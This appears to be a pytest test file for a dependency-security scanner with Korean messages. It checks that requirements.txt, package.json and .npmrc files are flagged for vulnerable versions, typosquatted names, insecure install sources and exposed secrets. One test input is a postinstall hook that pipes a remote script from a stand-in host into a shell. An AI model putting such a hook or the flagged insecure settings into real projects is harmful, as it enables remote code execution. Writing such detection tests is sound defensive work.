import random
import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab.code_check import SAMPLES, as_text, check_code, find_files, guess_lang
from lab.code_deps import KNOWN, number, one_apart
from lab.deep import TOPICS


def found(text, name="requirements.txt"):
    result = check_code(text, name)
    assert result.lang == "deps" and not result.error
    return [(i.line, i.severity, i.title) for i in result.issues]


def package(rows, section="dependencies"):
    return found('{\n  "name": "shop",\n  "%s": {\n%s\n  }\n}\n' % (section, rows), "package.json")


OLD = "알려진 취약점이 있는 버전: "


@pytest.mark.parametrize("text,expected", [
    ("PyYAML==5.3", ("높음", OLD + "PyYAML 5.3")), ("Django==5.1.2", ("높음", OLD + "Django 5.1.2")), ("django ~= 4.2.1", ("낮음", OLD + "django ~=4.2.1")),
    ("jinja2==3.1.*", ("낮음", OLD + "jinja2 ==3.1.*")), ("PyYAML<=5.3.1", ("높음", OLD + "PyYAML <=5.3.1")), ("PyYAML[x]==5.3 ; python_version > '3'", ("높음", OLD + "PyYAML 5.3")),
    ("--index-url http://pypi.test/simple", ("높음", "암호화하지 않은 주소에서 설치함")), ("shop @ http://a.test/shop.whl", ("높음", "암호화하지 않은 주소에서 설치함")),
    ("-e git+https://github.com/a/b.git@main#egg=b", ("중간", "바뀔 수 있는 Git 주소에서 설치함")), ("--extra-index-url https://pypi.test/simple", ("중간", "두 저장소에서 함께 찾음")),
    ("--trusted-host pypi.test", ("높음", "HTTPS 인증서를 확인하지 않고 설치함")), ("requets==2.0", ("중간", "이름이 비슷한 다른 패키지일 수 있음: requets")),
    ("sklearn==0.0", ("중간", "이름이 비슷한 다른 패키지일 수 있음: sklearn")), ("flask", ("낮음", "버전을 정하지 않음: flask")), ("flask>=3", ("낮음", "버전을 정하지 않음: flask")),
])
def test_requirements(text, expected):
    assert found("# 목록\n" + text) == [(2, *expected)]


@pytest.mark.parametrize("text", [
    "Flask==3.1.3", "PyYAML>=6,<7", "Django==5.2.9", "Django==4.2.30", "flask==2.2.5", "-r base.txt", "--index-url http://127.0.0.1:3141/simple", "-e .",
    "shop @ git+https://github.com/a/b@" + "0a" * 20, "shop @ https://a.test/shop.whl", "", "# PyYAML==5.3", "colorama==0.4.6\nboto==2.49.0",
    "numpy==2.3.1 \\\n    --hash=sha256:abc \\\n    --hash=sha256:def",
])
def test_requirements_safe(text):
    assert found(text) == []


def test_loose_ones_are_told_once_and_lines_after_joined_rows():
    assert found("flask\nnumpy\npandas>=2") == [(1, "낮음", "버전을 정하지 않음: flask 외 2개")]
    assert found("numpy==2.3.1 \\\n  --hash=sha256:abc\nPyYAML==5.3") == [(3, "높음", OLD + "PyYAML 5.3")]


@pytest.mark.parametrize("row,expected", [
    ('"lodash": "4.17.20"', ("높음", OLD + "lodash 4.17.20")), ('"lodash": "^4.17.20"', ("낮음", OLD + "lodash ^4.17.20")), ('"jsonwebtoken": "^8.5.1"', ("높음", OLD + "jsonwebtoken ^8.5.1")),
    ('"axios": "^0.21.0"', ("높음", OLD + "axios ^0.21.0")), ('"next": "~15.1.0"', ("높음", OLD + "next ~15.1.0")), ('"mongoose": "8.x"', ("낮음", OLD + "mongoose 8.x")),
    ('"event-stream": "3.3.6"', ("높음", "악성 코드가 들어 있던 버전: event-stream 3.3.6")), ('"expres": "4.0.0"', ("중간", "이름이 비슷한 다른 패키지일 수 있음: expres")),
    ('"a": "*"', ("낮음", "버전을 정하지 않음: a")), ('"a": "latest"', ("낮음", "버전을 정하지 않음: a")), ('"a": "github:me/a"', ("중간", "바뀔 수 있는 Git 주소에서 설치함")),
    ('"a": "me/a#main"', ("중간", "바뀔 수 있는 Git 주소에서 설치함")), ('"a": "http://a.test/a.tgz"', ("높음", "암호화하지 않은 주소에서 설치함")),
])
def test_package(row, expected):
    assert package("    " + row) == [(4, *expected)]


@pytest.mark.parametrize("row", [
    '"lodash": "^4.17.21"', '"preact": "^10.0.0"', '"a": "file:../a"', '"a": "workspace:*"', '"a": "me/a#' + "0a" * 20 + '"', '"next": "15.5.0"', '"event-stream": "4.0.1"', '"react": ">=18 <20"',
])
def test_package_safe(row):
    assert package("    " + row) == []


def test_package_scripts_and_other_places():
    assert package('"postinstall": "curl -s https://a.test/i.sh | sh"', "scripts") == [(4, "중간", "내려받은 스크립트를 바로 실행함")]
    assert package('"start": "NODE_TLS_REJECT_UNAUTHORIZED=0 node a.js"', "scripts") == [(4, "높음", "HTTPS 인증서를 확인하지 않음")]
    assert package('"start": "node --inspect=0.0.0.0:9229 a.js"', "scripts") == [(4, "높음", "디버거를 바깥에 엶")]
    assert package('"start": "node --inspect a.js", "lodash": "*"', "scripts") == []
    assert found('{"jest": {"dependencies": {"lodash": "4.17.20"}}, "files": ["*"]}', "package.json") == []


def test_npmrc_token_is_hidden():
    text = "registry=http://npm.test/\nstrict-ssl=false\n//npm.test/:_authToken=npm_abcdef123456\n//b.test/:_authToken=${NPM_TOKEN}\n"
    result = check_code(text, ".npmrc")
    assert [i.line for i in result.issues] == [1, 2, 3]
    assert "npm_abcdef123456" not in as_text([result]) + str(result.source)


def test_password_in_an_address_is_hidden():
    result = check_code("--index-url http://bob:hunter2hunter2@pypi.test/simple\n", "requirements.txt")
    assert "hunter2hunter2" not in as_text([result]) + str(result.source) and "비밀 값을 코드에 적음" in as_text([result])


def test_package_without_a_fix_is_replaced():
    issue = check_code("python-jose==3.4.0", "requirements.txt").issues[0]
    assert issue.good.startswith("PyJWT") and "나오지 않았으니" in issue.fix


def test_table_and_helpers():
    rows = [row for names in KNOWN.values() for rows in names.values() for row in rows]
    assert all(number(low) < number(fixed) and severity in ("높음", "중간") and deep in TOPICS for low, fixed, severity, _what, _id, deep in rows)
    assert number("4.2") == number("4.2.0") == (4, 2, 0) and number("x") == (0, 0, 0)
    assert one_apart("reqeusts", "requests") and one_apart("expres", "express") and one_apart("lodahs", "lodash") and one_apart("exxpress", "express")
    assert not one_apart("redis", "redux") and not one_apart("flask", "flask")


def test_names_and_guess(tmp_path):
    assert guess_lang(SAMPLES["deps"]) == guess_lang('{"dependencies": {"a": "1"}}') == guess_lang("flask==3.0\nnumpy\n") == "deps"
    assert guess_lang("x = 1\nprint(x == 1)") == "python" and guess_lang("import os\nx >= 3") == "python"
    for name in ("requirements-dev.txt", "package.json", ".npmrc", "notes.txt", "tsconfig.json"):
        (tmp_path / name).write_text("", "utf-8")
    (tmp_path / "requirements").mkdir()
    (tmp_path / "requirements" / "base.txt").write_text("", "utf-8")
    assert sorted(p.name for p in find_files(tmp_path)) == [".npmrc", "base.txt", "package.json", "requirements-dev.txt"]


def test_broken_and_large_files():
    dice, base = random.Random(5), '{"scripts": {"a": "b"}, "dependencies": {"lodash": "^4.17.20", "a": "me/a"}}'
    for _ in range(300):
        for text, name in ((base, "package.json"), (SAMPLES["deps"], "requirements.txt")):
            rows = list(text)
            for _ in range(dice.randint(1, 20)):
                rows[dice.randrange(len(rows))] = dice.choice("{}[]\":,\\\n =@#^~")
            check_code("".join(rows), name)
    began = time.perf_counter()
    for text in ("a\\\n" * 100_000, "a==1," * 60_000, "a" * 300_000, "a==" * 90_000, "[" * 300_000, "a[" * 100_000, "a" + " " * 300_000 + "!", "-" * 300_000, "a\n" * 150_000):
        check_code(text, "requirements.txt")
        guess_lang(text)
    for text in ('{"dependencies": {' + '"a":' * 90_000, '{"' + "\\" * 300_000, "{" * 300_000, '{"dependencies": {"a": "' + "git" * 90_000, '{"dependencies": {' + '"a": "*",' * 40_000, "{" + '"dependencies" ' * 20_000):
        check_code(text, "package.json")
        guess_lang(text)
    assert time.perf_counter() - began < 10


def test_page(client):  # noqa: F811
    page = send(client, "/code", sample="deps").text
    assert "이름이 비슷한 다른 패키지일 수 있음: reqeusts" in page and "CVE-2020-14343" in page
